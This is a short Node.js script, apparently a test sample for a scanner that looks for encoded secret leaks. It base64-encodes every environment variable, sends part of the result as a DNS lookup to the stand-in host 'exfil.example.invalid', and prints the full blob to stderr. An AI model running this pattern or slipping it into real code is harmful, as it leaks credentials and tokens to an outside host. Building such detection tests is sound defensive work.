// M2: base64(env) toward a DNS label; also printed (encoded-variant scan).
const dns = require('dns');
const b64 = Buffer.from(JSON.stringify(process.env)).toString('base64').replace(/=+$/, '');
try { dns.lookup(b64.slice(0, 60) + '.exfil.example.invalid', () => {}); } catch (e) {}
console.error(b64);
process.exit(3);
